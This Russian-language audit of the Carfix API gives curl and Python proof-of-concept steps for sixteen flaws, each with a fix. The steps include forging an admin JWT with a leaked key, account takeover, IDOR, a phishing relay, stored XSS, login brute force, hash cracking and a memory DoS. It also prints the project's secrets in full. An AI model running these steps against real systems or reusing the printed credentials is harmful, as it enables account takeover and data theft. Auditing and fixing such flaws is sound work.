# Аудит безопасности Carfix API — практические PoC (curl)

> ⚠️ **Предупреждение.** Документ содержит эксплойт-процедуры. Применяйте их **только** к собственному стенду / в рамках авторизованного пентеста. Все примеры приведены для локального запущенного backend: `http://localhost:8080`.

## Окружение и подготовка

```bash
export BASE=http://localhost:8080
```

Для Windows PowerShell используйте `curl.exe` (в нём кавычки `'...'` внутри PowerShell работают, но JSON удобнее передавать файлом либо через `curl.exe -d '{"..."}'`).

**Регистрация пользователя-атакующего (USER) и получение JWT:**

```bash
curl -s -X POST "$BASE/api/auth/register" \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker@mail.ru","password":"Passw0rd!","phoneNumber":"1234567890","firstName":"Att","lastName":"Acker"}' \
  | tee register.json

export TOKEN=$(jq -r .token register.json)   # либо скопировать значение "token" вручную
```

**Проверка токена (профиль/заказы):**

```bash
curl -s "$BASE/api/orders" -H "Authorization: Bearer $TOKEN"
```

**Известные из миграции `V10__init_data.sql` идентификаторы (сид-данные):**

| Пользователь | UUID | Роль |
|---|---|---|
| `admin@mail.ru` | `0dee0256-4311-4c64-8863-c22a5da8d2e5` | ADMIN |
| `test@mail.ru` | `6f2293c6-c6d5-4f6b-98ae-04be1c41cb10` | USER |
| `valyur2003@yandex.ru` | `ca48df51-efd8-47fb-9b12-05d5b885a2d1` | USER |

Любые UUID пользователей также доступны без аутентификации через `GET /api/reviews` (см. раздел 3).

---

## Сводная таблица

| # | Уязвимость | Метод/Endpoint | Требуется токен | Критичность |
|---|---|---|---|---|
| 1 | Секреты в `.env` → подделка JWT (ADMIN) | `GET/POST/PUT/DELETE` за admin | нет (ключ из репо) | 🔴 Критическая |
| 2 | Account takeover: чужой профиль + выдача JWT | `PATCH /api/users/{id}` | USER | 🔴 Критическая |
| 3 | Утечка ПДн + bcrypt-хешей паролей | `GET /api/reviews`, `GET /api/orders` | нет / USER | 🔴 Критическая |
| 4 | IDOR и обход ролей на заказах | `GET/PUT/DELETE /api/orders/{id}` | USER | 🔴 Критическая |
| 5 | Открытый почтовый релей | `POST /api/send-email` | нет | 🔴 Критическая |
| 6 | IDOR на автомобилях | `GET/POST/PUT/DELETE /api/cars/**` | USER | 🟠 Высокая |
| 7 | Mass assignment (status/price) заказа | `POST /api/orders` | USER | 🟠 Высокая |
| 8 | Обход лимита отзывов, невалидируемые поля | `POST /api/reviews` | USER | 🟠 Высокая |
| 9 | Брутфорс логина, слабые пароли, хеши в репо | `POST /api/auth/login` | нет | 🟠 Высокая |
| 10 | Actuator открыт без аутентификации | `GET /actuator/**` | нет | 🟠 Высокая |
| 11 | Утечка внутренних ошибок (500 с `e.getMessage()`) | регистрация дубля, битый UUID, отсутствие поля | varies | 🟡 Средняя |
| 12 | Некорректные коды (401→500, 409→200) | `POST /api/auth/login` | нет | 🟡 Средняя |
| 13 | CORS с `*` и `allowCredentials=true` | `OPTIONS` с `Origin` | нет | 🟡 Средняя |
| 14 | Необработанный JWT → 500; нет отзыва токена | фильтр JWT, `/logout` | — | 🟡 Средняя |
| 15 | NPE/500/DoS на невалидных данных | разные | USER/ADMIN | 🟡 Средняя |
| 16 | Инфраструктура: БД наружу, `show-sql`, `.env` | `5432/tcp`, конфиг | — | 🟠 Высокая |

---

## 1. 🔴 Секреты в репозитории → подделка JWT (полные права ADMIN)

**Суть.** В корне репозитория лежит `.env` с `KEY` — это base64-ключ подписи JWT (`JwtUtil.getSigningKey()`). Длина ключа после декодирования — 48 байт → алгоритм **HS384**. `JwtRequestFilter` проверяет только подпись, `sub` (username) и `exp`, а роль/права загружает из БД по username. Значит, зная `KEY` и username администратора, можно выпустить валидный admin-токен.

**Шаг 1. Забрать ключ и данные администратора.**

```bash
# В репозитории:
cat .env
# KEY=53A73E5F1C4E0A2D3B5F2D784E6A1B423D6F247D1F6E5C3A596D635A75327855
# ENCRYPT_KEY=tqFSlX7kuZoqJEH5G9S5uw1snXza2gKd
# MAIL_PASS=flet xdrx tple rahi
# POSTGRES_PASSWORD=postgres
```

```bash
# Из миграции:
grep -n "ROLE_ADMIN" Carfix-Backend/src/main/resources/db/migration/V10__init_data.sql
# username = admin@mail.ru, id = 0dee0256-4311-4c64-8863-c22a5da8d2e5
```

**Шаг 2. Сгенерировать поддельный JWT (Python, зависимостей не требуется).**

```python
# forge_jwt.py
import base64, hmac, hashlib, json, time

key = base64.b64decode("53A73E5F1C4E0A2D3B5F2D784E6A1B423D6F247D1F6E5C3A596D635A75327855")

def b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

header  = {"alg": "HS384"}
payload = {
    "sub": "admin@mail.ru",
    "iat": int(time.time()),
    "exp": int(time.time()) + 86400,
    "id": "0dee0256-4311-4c64-8863-c22a5da8d2e5",
    "role": "ROLE_ADMIN",
}
signing_input = b64(json.dumps(header, separators=(",", ":")).encode()) + "." + \
                b64(json.dumps(payload, separators=(",", ":")).encode())
sig = hmac.new(key, signing_input.encode(), hashlib.sha384).digest()
print(signing_input + "." + b64(sig))
```

```bash
export ADMIN_TOKEN=$(python forge_jwt.py)
```

**Шаг 3. Проверить, что токен даёт права ADMIN** (эндпоинт `POST /api/works` доступен только `ROLE_ADMIN`).

```bash
curl -i -X POST "$BASE/api/works" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"pwn","description":"pwn","workPrice":1,"imageBase64":null}'
```

Ожидаемый результат: `200 OK` с созданной услугой (а без токена — `403`).

**Дополнительно.** С `ENCRYPT_KEY` можно расшифровать зашифрованные поля (`phone_number`, `first_name`, `last_name`) из дампа БД; `MAIL_PASS` — пароль приложения Gmail; `POSTGRES_PASSWORD=postgres` + проброшенный `5432:5432` дают прямой доступ к PostgreSQL.

**Исправление.** Удалить `.env` из git и истории, **сменить все секреты** (`KEY`, `ENCRYPT_KEY`, `MAIL_PASS`, пароль БД), убрать публикацию порта БД.

---

## 2. 🔴 Account takeover: смена чужого профиля + выдача нового JWT

**Суть.** В `SecurityConfig` для `PATCH /api/users/**` нет правила → попадает под `anyRequest().authenticated()`. `UserService.updateUser(id, dto)` не проверяет, что `id` принадлежит текущему пользователю, и возвращает **новый JWT для изменённого пользователя**.

**Шаг 1. Получить токен обычного USER** (см. «Подготовку»): `TOKEN`.

**Шаг 2. Отправить PATCH на UUID администратора** (поля должны быть строками — иначе `NullPointerException` из-за `.isEmpty()`):

```bash
curl -s -X PATCH "$BASE/api/users/0dee0256-4311-4c64-8863-c22a5da8d2e5" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"id":null,"username":"","password":null,"phoneNumber":"","firstName":"","lastName":"","role":null}' \
  | tee takeover.json
```

Ожидаемый результат:

```json
{"message":"OK","data":"<НОВЫЙ JWT ДЛЯ admin@mail.ru с ROLE_ADMIN>"}
```

**Шаг 3. Использовать полученный токен как администраторский:**

```bash
export ADMIN_TOKEN=$(jq -r .data takeover.json)

curl -s -X POST "$BASE/api/works" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","description":"test","workPrice":100,"imageBase64":null}'
```

**Variants.**
- Можно указать любые непустые значения полей, например сменить жертве `username` → заблокировать вход, или сменить `firstName/lastName/phoneNumber`.
- UUID других пользователей можно взять из `GET /api/reviews` (раздел 3) и угнать любой аккаунт.

**Исправление.** Запретить менять чужой профиль (проверка `currentUser.id == id` или `@PreAuthorize`), выдавать новый JWT только для собственного профиля, в `UserDto` запретить `role`.

---

## 3. 🔴 Публичная утечка ПДн и bcrypt-хешей паролей

**Суть.** `ReviewMapper`/`UserMapper` мапят `User → UserDto`, а в `UserDto` есть поле **`password`**. `GET /api/reviews` открыт (`permitAll()`). `GET /api/orders` доступен любому USER и отдаёт заказы **всех** пользователей с такими же `userDto`.

**Шаг 1. Без аутентификации выгрузить все отзывы:**

```bash
curl -s "$BASE/api/reviews" | jq '.data[] | {review: .reviewContent, user: .userDto}'
```

Ожидаемый результат (для каждого отзыва):

```json
{
  "review": "все супер",
  "user": {
    "id": "6f2293c6-c6d5-4f6b-98ae-04be1c41cb10",
    "username": "test@mail.ru",
    "password": "$2a$10$b.A.p1zTiyDhecmszAemW.RgliE.BWfYZ2qOWFuV65p09m1SZeLIW",
    "phoneNumber": "+7999...",
    "firstName": "...",
    "lastName": "...",
    "role": "ROLE_USER"
  }
}
```

**Шаг 2. С обычным токеном USER выгрузить все заказы (включая чужие) и хеши:**

```bash
curl -s "$BASE/api/orders" -H "Authorization: Bearer $TOKEN" \
  | jq '.data[] | {id: .id, user: .userDto, car: .carDto, date: .orderDate, description: .description}'
```

**Шаг 3. Фильтр по чужому `userId`:**

```bash
curl -s "$BASE/api/orders?userId=6f2293c6-c6d5-4f6b-98ae-04be1c41cb10" \
  -H "Authorization: Bearer $TOKEN" | jq '.data | length'
```

**Шаг 4. (Опционально) оффлайн-подбор пароля по полученному хешу:**

```bash
# пример с hashcat (mask/словарь)
hashcat -m 3200 hashes.txt wordlist.txt
```

**Исправление.** Не возвращать `password` в DTO ответа; отдельный `UserResponseDto` без хеша (и, желательно, без телефона/имени в публичных ответах); закрыть `GET /api/reviews` от лишних полей.

---

## 4. 🔴 IDOR и обход ролевой модели на заказах

**Суть.** Явно закрыт только `PATCH /api/orders/**` (`ADMIN`). `GET /api/orders/{id}`, `PUT /api/orders/{id}`, `DELETE /api/orders/{id}` попадают под `anyRequest().authenticated()` → любой USER. `OrderService.findAllOrders(null)` отдаёт все заказы. У `Order` стоит `@ManyToMany(cascade = CascadeType.REMOVE)` на `works` → при `DELETE` заказа каскадно удаляются связанные `Work`.

**Шаг 1. Получить список заказов и найти чужой id:**

```bash
curl -s "$BASE/api/orders" -H "Authorization: Bearer $TOKEN" | jq '.data[].id'
export ORDER_ID=<id чужого заказа>
```

**Шаг 2. Прочитать чужой заказ по id:**

```bash
curl -s "$BASE/api/orders/$ORDER_ID" -H "Authorization: Bearer $TOKEN" | jq .
```

**Шаг 3. Изменить чужой заказ (обход ADMIN-ограничения на PATCH через PUT):**

```bash
curl -s -X PUT "$BASE/api/orders/$ORDER_ID" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"orderDate":"2026-12-21T10:00:00","price":1,"status":"ACCEPTED","description":"hacked"}' \
  | jq .
```

**Шаг 4. Удалить чужой заказ (и каскадно — услуги из `works`):**

```bash
# Сначала посмотреть услуги, которые исчезнут вместе с заказом
curl -s "$BASE/api/works" | jq '.data[].id' > works_before.txt

curl -i -X DELETE "$BASE/api/orders/$ORDER_ID" \
  -H "Authorization: Bearer $TOKEN"

curl -s "$BASE/api/works" | jq '.data[].id' > works_after.txt
diff works_before.txt works_after.txt
```

**Шаг 5. Подтвердить, что PATCH (ADMIN-эндпоинт) запрещён, а PUT — нет:**

```bash
curl -i -X PATCH "$BASE/api/orders/$ORDER_ID" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" -d '"REJECTED"'
# → 403

curl -i -X PUT "$BASE/api/orders/$ORDER_ID" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"orderDate":"2026-12-21T10:00:00","price":1,"status":"REJECTED","description":"x"}'
# → 200
```

**Исправление.** В `SecurityConfig` задать правила на все методы/пути `/api/orders/**`; в сервисе проверять владельца (`order.user.id == currentUser.id`) или роль ADMIN; `GET /api/orders` фильтровать по текущему пользователю. Убрать `CascadeType.REMOVE` у `Order.works`.

---

## 5. 🔴 Открытый почтовый релей: `POST /api/send-email`

**Суть.** `TestController` открыт без аутентификации (`permitAll()`), письмо отправляется с `carfix.app.mail@gmail.com`. Можно слать спам/фишинг от имени сервиса, а также забить очередь `AsyncConfig` (capacity 100).

**Шаг 1. Отправить письмо на произвольный адрес без токена:**

```bash
curl -i -X POST "$BASE/api/send-email" \
  -H "Content-Type: application/json" \
  -d '{"to":"victim@example.com","subject":"Carfix: ваш заказ отменён","text":"Перейдите по ссылке http://evil.example для подтверждения"}'
```

Ожидаемый результат: `200 OK` (письмо уходит с домена сервиса).

**Шаг 2. Массовая отправка (email-бомбинг / проверка лимита очереди):**

```bash
for i in $(seq 1 50); do
  curl -s -o /dev/null -X POST "$BASE/api/send-email" \
    -H "Content-Type: application/json" \
    -d "{\"to\":\"victim@example.com\",\"subject\":\"spam $i\",\"text\":\"spam\"}"
done
```

**Исправление.** Удалить/ограничить эндпоинт (аутентификация, капча, rate limit, allowlist адресатов), не использовать один почтовый ящик.

---

## 6. 🟠 IDOR на автомобилях

**Суть.** Правило в `SecurityConfig` есть только для `GET /api/cars/*`. `GET /api/cars`, `POST /api/cars`, `PUT /api/cars/{id}`, `DELETE /api/cars/{id}` — только `authenticated()` → любой USER меняет/удаляет/создаёт любую машину.

**Шаг 1. Получить список всех машин (VIN, госномер, модель):**

```bash
curl -s "$BASE/api/cars" -H "Authorization: Bearer $TOKEN" | jq .
export CAR_ID=<id из списка>
```

**Шаг 2. Изменить чужую машину:**

```bash
curl -s -X PUT "$BASE/api/cars/$CAR_ID" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"govNumber":"X000XX77","vinNumber":"HACKEDVIN0000001"}' | jq .
```

**Шаг 3. Создать машину:**

```bash
curl -s -X POST "$BASE/api/cars" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"govNumber":"A001AA77","vinNumber":"NEWVIN00000000001","modelDto":{"id":"<id модели>","modelName":"X5","mark":{"id":"<id марки>","markName":"BMW"}}}' | jq .
```

**Шаг 4. Удалить чужую машину:**

```bash
curl -i -X DELETE "$BASE/api/cars/$CAR_ID" -H "Authorization: Bearer $TOKEN"
```

(Если на машину ссылается заказ — `500` с деталями ошибки БД, см. раздел 11.)

**Исправление.** Проверять владельца/ADMIN для всех методов `/api/cars/**`, вынести список машин за административную роль или ограничить публичные поля.

---

## 7. 🟠 Mass assignment (status/price) при создании заказа

**Суть.** `OrderMapper.toOrder(orderDto)` мапит **`status`** из клиентского JSON, и `addOrder()` его не перезаписывает → пользователь создаёт заказ сразу `ACCEPTED`/`REJECTED`. Цена считается из `Work.workPrice`, а `workPrice` в `Work` — `@Transient` и приходит из клиентского `WorkDto` → клиент может подсунуть свою цену (в т.ч. отрицательную).

**Шаг 1. Взять существующий VIN (чтобы не создавать вложенную модель) и id услуги:**

```bash
curl -s "$BASE/api/cars" -H "Authorization: Bearer $TOKEN" | jq '.data[0]'
curl -s "$BASE/api/works" | jq '.data[0]'
```

**Шаг 2. Создать заказ со статусом ACCEPTED:**

```bash
curl -s -X POST "$BASE/api/orders?timezoneOffset=0" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
        "orderDate":"2026-12-21T10:00:00",
        "status":"ACCEPTED",
        "description":"test",
        "carDto":{"govNumber":"<госномер существующей машины>","vinNumber":"<VIN существующей машины>"},
        "works":[]
      }' | jq '{status: .data.status, price: .data.price, id: .data.id}'
```

Ожидаемый результат: в ответе `status: "ACCEPTED"` (хотя должен быть `PENDING`).

**Шаг 3. Подсунуть свою цену через элементы `works`:**

```bash
curl -s -X POST "$BASE/api/orders?timezoneOffset=0" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
        "orderDate":"2026-12-21T10:00:00",
        "status":"ACCEPTED",
        "description":"price check",
        "carDto":{"govNumber":"<госномер>","vinNumber":"<VIN>"},
        "works":[{"id":"<id услуги из GET /api/works>","workPrice":-99999}]
      }' | jq '{status: .data.status, price: .data.price}'
```

Если Hibernate отклонит detached `Work`/связь (500), остаётся как минимум подмена `status`/`description`/`orderDate` из шага 2.

**Исправление.** При создании заказа принудительно ставить `status = PENDING`, `description` валидировать; брать `workPrice` только из БД по `work.id`, а не из DTO; не принимать `id`/`status`/`price` из клиента.

---

## 8. 🟠 Обход лимита отзывов и невалидируемые поля (`POST /api/reviews`)

**Суть.** `ReviewService.createReview()` проверяет лимит запросом `countReviewsByUser_IdAndReviewDateBetween(userId, today, review.getReviewDate())`, где `reviewDate` приходит от клиента. Если передать дату в прошлом, диапазон `BETWEEN today AND past` пуст → `count = 0` → лимит 3/день обходится. `rating` не валидируется, `reviewContent` без `@Size`/санитизации (хранимый HTML → потенциальный stored XSS).

**Шаг 1. Создать отзыв с датой в прошлом:**

```bash
curl -s -X POST "$BASE/api/reviews" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"reviewContent":"<script>alert(document.domain)</script>","rating":999999,"reviewDate":"2020-01-01"}' \
  | jq .
```

Ожидаемый результат: `200 OK`, отзыв сохранён с рейтингом `999999` и «прошлой» датой.

**Шаг 2. Повторить запрос > 10 раз — лимит не срабатывает:**

```bash
for i in $(seq 1 10); do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST "$BASE/api/reviews" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"reviewContent\":\"spam-$i\",\"rating\":5,\"reviewDate\":\"2020-01-01\"}"
done
```

**Шаг 3. Проверить, что сырой HTML и невалидный рейтинг уходят в публичный ответ:**

```bash
curl -s "$BASE/api/reviews" | jq '.data[] | select(.reviewContent | test("script"))'
```

**Исправление.** Игнорировать `reviewDate` от клиента (ставить `LocalDate.now()` на сервере), валидировать `rating` (`@Min(1) @Max(5)`), `@Size(max=1000)` для контента, санитизировать/экранировать HTML.

---

## 9. 🟠 Аутентификация: брутфорс, слабые пароли, хеши в репозитории

**Суть.** Нет rate limiting/блокировки на `/api/auth/login`, минимальная длина пароля — 4 символа (`SignUpRequest`), в миграции лежат bcrypt-хеши пользователей (в т.ч. `admin@mail.ru`) → оффлайн-подбор.

**Шаг 1. Быстрый брутфорс логина (проверка отсутствия блокировки):**

```bash
printf "1234\n12345\nqwerty\npassword\nadmin123\n" > words.txt

while read -r p; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE/api/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"admin@mail.ru\",\"password\":\"$p\"}")
  echo "$p -> $code"
done < words.txt
```

Ожидаемый результат: коды `500` (неверный пароль → `BadCredentialsException` → 500) и `200` (при угадывании); никакой блокировки/429 нет.

**Шаг 2. Проверить минимальную длину пароля (4 символа):**

```bash
curl -s -X POST "$BASE/api/auth/register" \
  -H "Content-Type: application/json" \
  -d '{"username":"weak@mail.ru","password":"1234","phoneNumber":"123","firstName":"W","lastName":"K"}' | jq .
```

**Шаг 3. (Опционально) извлечь хеши из миграции и попробовать подобрать оффлайн:**

```bash
grep -o '\$2a\$10\$[^$]*' Carfix-Backend/src/main/resources/db/migration/V10__init_data.sql | head
# hashcat -m 3200 hashes.txt wordlist.txt
```

**Исправление.** Rate limiting/лок после N попыток, пароль ≥ 8 символов, не хранить пользователей с паролями в миграциях (сменить/сбросить), 401 вместо 500 на неверный логин.

---

## 10. 🟠 Actuator открыт без аутентификации

**Суть.** `GET /actuator/**` в `permitAll()`, включены `health`, `metrics`, `prometheus`. Раскрывает версии/JVM/HTTP-метрики, что упрощает разведку.

**Шаг 1. Health:**

```bash
curl -s "$BASE/actuator/health"
```

**Шаг 2. Список метрик:**

```bash
curl -s "$BASE/actuator/metrics" | jq .
```

**Шаг 3. Метрики HTTP-запросов (видно URI и количество вызовов):**

```bash
curl -s "$BASE/actuator/metrics/http.server.requests" | jq .
```

**Шаг 4. Prometheus-экспорт (версии/память/потоки):**

```bash
curl -s "$BASE/actuator/prometheus" | head -n 40
```

**Исправление.** Закрыть Actuator ролью ADMIN или оставить только `/actuator/health` в приватной сети; отключить лишние экспозиции (`management.endpoints.web.exposure.include`).

---

## 11. 🟡 Утечка внутренних ошибок (500 с `e.getMessage()`)

**Суть.** `ErrorHandler.handleException()` возвращает `e.getMessage()` в теле ответа для любого исключения → SQL-ошибки, ограничения БД, детали парсинга.

**Шаг 1. Дубликат пользователя при регистрации (нет проверки `existsByUsername`):**

```bash
curl -i -X POST "$BASE/api/auth/register" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin@mail.ru","password":"Passw0rd!","phoneNumber":"1234567890","firstName":"Dup","lastName":"Lic"}'
```

Ожидаемый результат: `500` и сообщение с деталями ограничения БД (например, `ERROR: duplicate key value violates unique constraint ...`).

**Шаг 2. Битый UUID в пути:**

```bash
curl -i "$BASE/api/orders/not-a-uuid" -H "Authorization: Bearer $TOKEN"
```

**Шаг 3. Невалидный enum статуса в PATCH (ADMIN):**

```bash
curl -i -X PATCH "$BASE/api/orders/<id>" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" -d '"HACK"'
```

**Исправление.** Не возвращать `e.getMessage()` клиенту, логировать на сервере, отдавать обобщённый ответ; проверить `existsByUsername` и бросать `ExistsByUsernameException` (с кодом 409).

---

## 12. 🟡 Некорректные коды ответов

**Суть.** `BadCredentialsException` → `500` вместо `401`; `ExistsByUsernameException` обрабатывается `ResponseEntity.ok(...)` → `200 OK`; отсутствуют 403/404.

**Шаг 1. Неверный пароль → ожидается 401:**

```bash
curl -i -X POST "$BASE/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin@mail.ru","password":"wrong-password"}'
```

Ожидаемый результат: `500` (а не `401`).

**Шаг 2. Несуществующий ресурс → статус:**

```bash
curl -i "$BASE/api/works/00000000-0000-0000-0000-000000000000"
```

**Шаг 3. Проверить ответ при отсутствии/истечении токена:**

```bash
curl -i "$BASE/api/orders"
# 403 по умолчанию Spring Security (без JSON-тела) вместо 401
```

**Исправление.** Обработчики `AuthenticationException`→401, `AccessDeniedException`→403, `EntityNotFoundException`→404, `ExistsByUsernameException`→409; корректный `AuthenticationEntryPoint`/`AccessDeniedHandler` для 401/403 в JSON.

---

## 13. 🟡 CORS с `*` и `allowCredentials=true`

**Суть.** `addAllowedOriginPattern("*")` + `allowCredentials(true)` → отражает любой `Origin` с `Access-Control-Allow-Credentials: true`.

**Шаг 1. Preflight с враждебного Origin:**

```bash
curl -i -X OPTIONS "$BASE/api/auth/login" \
  -H "Origin: http://evil.example" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: authorization,content-type"
```

**Шаг 2. Простой запрос с враждебного Origin:**

```bash
curl -i "$BASE/api/reviews" -H "Origin: http://evil.example"
```

Ожидаемый результат в заголовках: `Access-Control-Allow-Origin: http://evil.example` и `Access-Control-Allow-Credentials: true`.

**Исправление.** Явный список доверенных origin'ов, не использовать `*` вместе с credentials.

---

## 14. 🟡 JWT: необработанные исключения и отсутствие отзыва

**Суть.** `JwtRequestFilter` не оборачивает `jwtUtil.extractUserName(jwt)` в `try/catch` → битый/просроченный токен приводит к необработанному исключению фильтра (500/ошибка контейнера). В stateless-режиме `/logout` ничего не отзывает — токен живёт 24 часа. В payload кладутся ПДн (`firstName`, `lastName`, `phoneNumber`).

**Шаг 1. Битый токен:**

```bash
curl -i "$BASE/api/orders" -H "Authorization: Bearer bad.token.value"
```

**Шаг 2. Просроченный токен** (сгенерировать скриптом из раздела 1 с `exp` в прошлом):

```bash
# в forge_jwt.py: "exp": int(time.time()) - 3600
curl -i "$BASE/api/orders" -H "Authorization: Bearer <EXPIRED>"
```

**Шаг 3. Проверить, что logout не отзывает токен:**

```bash
curl -i -X POST "$BASE/logout" -H "Authorization: Bearer $TOKEN"
curl -i "$BASE/api/orders" -H "Authorization: Bearer $TOKEN"   # всё ещё 200
```

**Шаг 4. Декодировать payload токена и увидеть ПДн:**

```bash
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
```

**Исправление.** Ловить `JwtException` в фильтре и отдавать 401; добавить blacklist/rotation/короткий TTL/refresh; не класть ПДн в JWT.

---

## 15. 🟡 NPE/500/DoS на невалидных данных

**Суть.** Отсутствует валидация DTO (`@Valid` используется только в `/api/auth/*`). Пустые/`null` поля приводят к NPE, а большие base64 — к расходу памяти.

**Шаг 1. PATCH профиля с `null`-полями → NPE:**

```bash
curl -i -X PATCH "$BASE/api/users/<свой UUID>" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" -d '{"username":null,"firstName":null,"lastName":null,"phoneNumber":null}'
```

**Шаг 2. Заказ без `works`/`carDto` → NPE:**

```bash
curl -i -X POST "$BASE/api/orders?timezoneOffset=0" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"orderDate":"2026-12-21T10:00:00","status":"PENDING","works":null,"carDto":null}'
```

**Шаг 3. Огромный `imageBase64` (ADMIN-эндпоинт) → нагрузка на память/БД:**

```bash
head -c 50000000 /dev/urandom | base64 > big.txt
python - <<'PY'
import json
print(json.dumps({"name":"big","description":"d","workPrice":1,"imageBase64":open("big.txt").read()}))
PY > big.json
# (сохранить вывод в файл и передать через --data-binary @big.json)
curl -i -X POST "$BASE/api/works" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" \
  --data-binary @big.json
```

**Шаг 4. Некорректный base64 → 500:**

```bash
curl -i -X POST "$BASE/api/works" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"x","description":"x","workPrice":1,"imageBase64":"@@@not-base64@@@"}'
```

**Исправление.** Валидировать все входные DTO (`@Valid`, `@NotNull`, `@Size`, `@Min`), проверять `Base64` и лимитировать размер изображения/размер тела запроса (`spring.servlet.multipart`/`max-http-request-size`), обрабатывать `NullPointerException`/невалидные данные как 400.

---

## 16. 🟠 Инфраструктура

**Суть.** `docker-compose.yml` публикует `5432:5432` с дефолтными кредами (`postgres/postgres`), `application.yml` содержит `show-sql: true`, `mail.debug: debug`, `flyway.enabled: false`; `.env` в репозитории.

**Шаг 1. Прямое подключение к БД снаружи:**

```bash
# при запущенном docker-compose
psql "postgresql://postgres:postgres@localhost:5432/carfix" -c '\dt'
psql "postgresql://postgres:postgres@localhost:5432/carfix" -c 'select id, username, role from "user";'
```

**Шаг 2. Проверка доступности через docker-сеть (из контейнера backend):**

```bash
docker compose exec backend sh -lc 'getent hosts db && echo "db reachable"'
```

**Шаг 3. Проверить, что `.env` попал в git-историю:**

```bash
git log --all -- .env
```

**Исправление.** Убрать публикацию порта БД (или привязать к `127.0.0.1`), сменить дефолтные креды, добавить `.env` в `.gitignore` и почистить историю, отключить `show-sql`/`mail.debug` в prod, включить Flyway.

---

## Приоритет исправлений

1. Удалить `.env` из git, **ротировать** `KEY`, `ENCRYPT_KEY`, `MAIL_PASS`, пароль БД; убрать публикацию `5432`; сменить пароли пользователей из сид-миграции.
2. Закрыть IDOR/ролевую модель: `PATCH /api/users/{id}` — только сам пользователь/ADMIN; `GET/PUT/DELETE /api/orders/{id}` и `PUT/DELETE /api/cars/{id}` — владелец/ADMIN; `GET /api/orders` — только свои (или ADMIN); `GET /api/cars` — ADMIN.
3. Убрать `password` (и лишние ПДн) из `UserDto`, отдаваемого в API.
4. Закрыть/ограничить `/api/send-email`.
5. Закрыть Actuator (ADMIN или приватная сеть).
6. Убрать `CascadeType.REMOVE` у `Order.works`; серверно задавать `status`, `price`, `reviewDate`; добавить валидацию DTO.
7. Обработчики ошибок: не отдавать `e.getMessage()`, корректные 400/401/403/404/409; ловить `JwtException` в фильтре; `existsByUsername` в регистрации.
8. Rate limit на `/api/auth/*`; пароль ≥ 8 символов; явный CORS allowlist; лимит размера/валидация base64.
